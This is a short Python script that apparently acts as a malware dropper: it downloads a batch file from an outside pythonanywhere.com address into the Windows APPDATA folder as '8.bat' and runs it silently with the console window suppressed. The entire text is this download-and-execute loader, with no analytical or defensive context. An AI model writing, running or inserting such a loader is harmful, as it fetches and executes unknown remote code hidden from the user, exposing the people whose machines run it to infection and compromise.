import urllib.request
import os
import time
import subprocess

t = "https://frvezdffvvvv.pythonanywhere.com/getrnr"

path,_ = urllib.request.urlretrieve(t, os.getenv('APPDATA')+"\\8.bat")
time.sleep(5)

subprocess.Popen(os.getenv('APPDATA')+"\\8.bat", creationflags=subprocess.CREATE_NO_WINDOW)

time.sleep(10)